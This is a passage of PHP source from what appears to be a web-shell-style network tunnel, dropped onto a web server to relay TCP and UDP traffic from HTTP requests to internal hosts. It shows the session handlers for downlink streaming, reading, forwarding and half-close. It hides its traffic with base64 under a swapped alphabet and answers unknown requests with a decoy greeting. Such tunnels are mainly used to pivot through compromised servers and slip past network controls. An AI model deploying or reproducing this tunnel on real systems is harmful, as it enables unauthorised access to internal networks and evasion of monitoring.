                stream_set_blocking($socket, false);
                while (($res = stream_socket_recvfrom($socket, 65497, 0, $packetPeer)) !== false && $res !== "")
                {
                    roger_touch_session($mark, $generation);
                    if($res === false)
                    {
                        $stateLock = roger_lock_acquire($lockfile);
                        roger_file_put_bool_unlocked($runfile, false);
                        roger_control_update_unlocked($controlfile, array("run" => false));
                        roger_lock_release($stateLock);
                        return;
                    }
                    $stateLock = roger_lock_acquire($lockfile);
                    roger_file_put_unlocked($udpactivityfile, strval(time()));
                    foreach (roger_udp_fragment_payload($res, $sessionUdpfrag) as $fragment) {
                        roger_file_append_unlocked($udppacketfile, roger_udp_queue_pack($fragment["data"], $fragment["meta"], $packetPeer));
                    }
                    roger_udp_queue_trim_unlocked($udppacketfile, $sessionMaxread);
                    roger_lock_release($stateLock);
                }
            }
            fclose($socket);
        }
        @header_remove('set-cookie');
        break;
    case "DISCONNECT":
        {
            roger_remove_session_files($mark, $generation);
            $rinfo[$STATUS] = 'OK';
        }
        break;
    case "CHECK": 
        {
            if ($registry["mark"] !== $mark) {
                $rinfo[$STATUS] = 'OK';
                $rinfo[$IP] = "";
                $rinfo[$PORT] = "";
                break;
            }
            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            $currentGeneration = roger_registry_matches($currentRegistry, $mark, $generation);
            $commandValue = $currentGeneration ? roger_file_get_unlocked($commandfile, "") : "";
            $address = $commandValue == "UDP" ? roger_file_get_unlocked($udppeerfile, "") : ($currentGeneration ? roger_file_get_unlocked($peerfile, "") : "");
            roger_lock_release($stateLock);
            $rinfo[$STATUS] = 'OK';
            $rinfo[$IP] = "";
            $rinfo[$PORT] = "";
            if ($address != "") {
                $address = roger_split_peer($address);
                $rinfo[$IP] = $address[0];
                $rinfo[$PORT] = $address[1];
            }
            @header_remove('set-cookie');
        }
        break;
    case "DOWNLINK":
        {
            $streamingResponse = true;
            $responseSettings = roger_session_settings($settings);
            roger_stream_headers();
            $sessionSeen = false;
            $missingSessionPolls = 0;
            $lastHeartbeat = microtime(true);
            $heartbeatInterval = 5.0;
            $sessionHalfClose = $responseSettings["halfclose"];
            $sessionMaxread = $responseSettings["maxread"];

            if ($registry["mark"] !== $mark) {
                $frame = array($STATUS => "FAIL", $ERROR => "Session is closed");
                roger_stream_write($frame, $responseSettings["servercomp"], $responseSettings["serverlimit"], $en, $de);
                exit;
            }

            while (true) {
                $stateLock = roger_lock_acquire($lockfile);
                $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
                if (!roger_registry_matches($currentRegistry, $mark, $generation)) {
                    roger_lock_release($stateLock);
                    $frame = array($STATUS => "FAIL", $ERROR => "Session is closed");
                    roger_stream_write($frame, $responseSettings["servercomp"], $responseSettings["serverlimit"], $en, $de);
                    break;
                }
                $controlState = roger_control_state_unlocked($controlfile);
                $running = $controlState["run"];
                $commandValue = $controlState["command"];
                $peerValue = $controlState["peer"];
                $remoteEof = $controlState["remote_eof"] || file_exists($eoffile);
                $remoteEofSent = $controlState["remote_eof_sent"];
                $sessionHalfClose = $responseSettings["halfclose"] || $controlState["halfclose"];
                $readBuffer = "";
                $packet = null;
                $consumePacket = false;
                $markRemoteEofSent = false;
                $closeAfterReadBuffer = false;
                if ($commandValue != "") {
                    $sessionSeen = true;
                }

                if ($commandValue == "UDP") {
                    $packet = roger_udp_queue_peek_unlocked($udppacketfile);
                    $consumePacket = $packet != null;
                } else if ($commandValue != "UDP") {
                    $readBuffer = roger_file_take_limit_unlocked($readfile, $sessionMaxread);
                    if (!$sessionHalfClose && $remoteEof) {
                        $closeAfterReadBuffer = true;
                    }
                }

                $sendRemoteEof = $commandValue != "UDP" && $sessionHalfClose && $remoteEof && !$remoteEofSent && strlen($readBuffer) == 0;
                if ($sendRemoteEof) {
                    $markRemoteEofSent = true;
                }

                if ($consumePacket || $markRemoteEofSent || $closeAfterReadBuffer) {
                    if ($markRemoteEofSent) {
                        roger_file_put_bool_unlocked($remoteeofsentfile, true);
                        roger_control_update_unlocked($controlfile, array("remote_eof_sent" => true));
                        roger_file_clear($eoffile);
                    }
                    if ($closeAfterReadBuffer) {
                        roger_file_put_bool_unlocked($runfile, false);
                        roger_control_update_unlocked($controlfile, array("run" => false));
                        roger_file_clear($eoffile);
                    }
                    if ($consumePacket && $packet != null) {
                        roger_udp_queue_take_unlocked($udppacketfile);
                    }
                }
                roger_lock_release($stateLock);
                $frame = array();
                if (!$sessionSeen && !$running && $commandValue == "" && $missingSessionPolls < 20) {
                    $missingSessionPolls++;
                    $frame[$STATUS] = "OK";
                    $frame[$CMD] = "HEARTBEAT";
                } else if ($commandValue == "UDP" && $packet != null) {
                    $frame[$STATUS] = "OK";
                    $frame[$CMD] = "DATA";
                    $frame[$DATA] = $packet["data"];
                    if ($packet["meta"] != "") {
                        $frame[$UDPFRAG] = $packet["meta"];
                    }
                    $address = roger_split_peer($packet["peer"]);
                    $frame[$IP] = $address[0];
                    $frame[$PORT] = $address[1];
                } else if (strlen($readBuffer) > 0) {
                    $frame[$STATUS] = "OK";
                    $frame[$CMD] = "DATA";
                    $frame[$DATA] = $readBuffer;
                } else if ($sendRemoteEof) {
                    $frame[$STATUS] = "OK";
                    $frame[$CMD] = "SHUT_WR";
                } else if ($running) {
                    if (microtime(true) - $lastHeartbeat < $heartbeatInterval) {
                        usleep(50000);
                        continue;
                    }
                    $frame[$STATUS] = "OK";
                    $frame[$CMD] = "HEARTBEAT";
                    $lastHeartbeat = microtime(true);
                    if ($commandValue == "UDP" && $peerValue != "") {
                        $address = roger_split_peer($peerValue);
                        $frame[$IP] = $address[0];
                        $frame[$PORT] = $address[1];
                    }
                } else {
                    $frame[$STATUS] = "FAIL";
                    $frame[$ERROR] = "Session is closed";
                }

                roger_stream_write($frame, $responseSettings["servercomp"], $responseSettings["serverlimit"], $en, $de);

                $sentRemoteEof = isset($frame[$CMD]) && $frame[$CMD] == "SHUT_WR";
                $sessionClosed = $frame[$STATUS] != "OK";
                if ($sentRemoteEof || $sessionClosed) {
                    break;
                }
                usleep(50000);
            }
            exit;
        }
        break;
    case "READ":
        {
            if ($registry["mark"] !== $mark) {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
                break;
            }
            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            if (!roger_registry_matches($currentRegistry, $mark, $generation)) {
                roger_lock_release($stateLock);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
                break;
            }
            $controlState = roger_control_state_unlocked($controlfile);
            $readBuffer = roger_file_take_unlocked($readfile);
            $running = $controlState["run"];
            $commandValue = $controlState["command"];
            $peerValue = $commandValue == "UDP" ? roger_file_get_unlocked($udppeerfile, "") : $controlState["peer"];
            $remoteEof = $controlState["remote_eof"] || file_exists($eoffile);
            $sessionHalfClose = false;
            if ($commandValue != "UDP") {
                $readSettings = roger_session_settings($settings);
                $sessionHalfClose = $readSettings["halfclose"] || $controlState["halfclose"];
            }
            $packet = null;
            if ($commandValue == "UDP") {
                $packet = roger_udp_queue_take_unlocked($udppacketfile);
            }
            roger_lock_release($stateLock);
            if ($running || $readBuffer != "" || $packet != null) {
                $rinfo[$STATUS] = 'OK';
                if ($commandValue == "UDP" && $packet != null) {
                    $rinfo[$DATA] = $packet["data"];
                    if ($packet["meta"] != "") {
                        $rinfo[$UDPFRAG] = $packet["meta"];
                    }
                    $address = roger_split_peer($packet["peer"]);
                    $rinfo[$IP] = $address[0];
                    $rinfo[$PORT] = $address[1];
                } else {
                    $rinfo[$DATA] = $readBuffer;
                    if ($sessionHalfClose && $remoteEof) {
                        $rinfo[$CMD] = "SHUT_WR";
                    }
                }
                if ($commandValue == "UDP" && $packet == null && $peerValue != "") {
                    $address = roger_split_peer($peerValue);
                    $rinfo[$IP] = $address[0];
                    $rinfo[$PORT] = $address[1];
                }
                header("Connection: Keep-Alive");
            } else {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
            }
        }
        break;
    case "FORWARD": {
            if ($registry["mark"] !== $mark) {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
                break;
            }
            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            $running = roger_registry_matches($currentRegistry, $mark, $generation) && roger_file_bool_unlocked($runfile);
            if(!$running){
                roger_lock_release($stateLock);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
                break;
            }
            if (array_key_exists($DATA, $info)) {
                $rawPostData = $info[$DATA];
                $commandValue = roger_file_get_unlocked($commandfile, "");
                if ($commandValue == "UDP") {
                    $udpPeer = roger_format_peer($info[$IP], $info[$PORT]);
                    roger_file_put_unlocked($udppeerfile, $udpPeer);
                    roger_control_update_unlocked($controlfile, array("peer" => $udpPeer));
                    $meta = isset($info[$UDPFRAG]) ? $info[$UDPFRAG] : "";
                    roger_file_put_unlocked($udpactivityfile, strval(time()));
                    list($complete, $packetData) = roger_udp_reassemble_file_unlocked($udpinfile, $rawPostData, $meta);
                    if ($complete) {
                        roger_file_append_unlocked($udpwritefile, roger_udp_queue_pack($packetData, "", $udpPeer));
                    }
                } else if (!roger_file_append_bounded_unlocked($tcpwritefile, $rawPostData, MAX_TCP_WRITE_QUEUE_SIZE)) {
                    roger_lock_release($stateLock);
                    $rinfo[$STATUS] = 'FAIL';
                    $rinfo[$ERROR] = 'TCP write queue limit exceeded';
                    break;
                }
                roger_lock_release($stateLock);
                $rinfo[$STATUS] = 'OK';
                header("Connection: Keep-Alive");
            } else {
                roger_lock_release($stateLock);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'POST data parse error';
            }
        }
        break;
    case "SHUT_WR": {
            if ($registry["mark"] !== $mark) {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
                break;
            }
            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            $running = roger_registry_matches($currentRegistry, $mark, $generation) && roger_file_bool_unlocked($runfile);
            if ($running) {
                roger_file_put_bool_unlocked($shutdownackfile, false);
                roger_file_put_bool_unlocked($shutdownfile, true);
            }
            roger_lock_release($stateLock);
            if ($running) {
                for ($i = 0; $i < 20; $i++) {
                    if (roger_file_bool($shutdownackfile)) {
                        break;
                    }
                    usleep(50000);
                }
            }
            if ($running) {
                $rinfo[$STATUS] = 'OK';
                header("Connection: Keep-Alive");
            } else {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
            }
        }
        break;
    default: {
        $sayhello = true;
    }
}
if ($streamingResponse) {
    exit;
}
if ( $sayhello ) {
    echo base64_decode(strtr("Roger says, 'All seems fine'", $de, $en));
} else {
    $responseSettings = roger_session_settings($settings);
    echo strtr(base64_encode(blv_encode($rinfo, $responseSettings["servercomp"], $responseSettings["serverlimit"])), $en, $de);
}
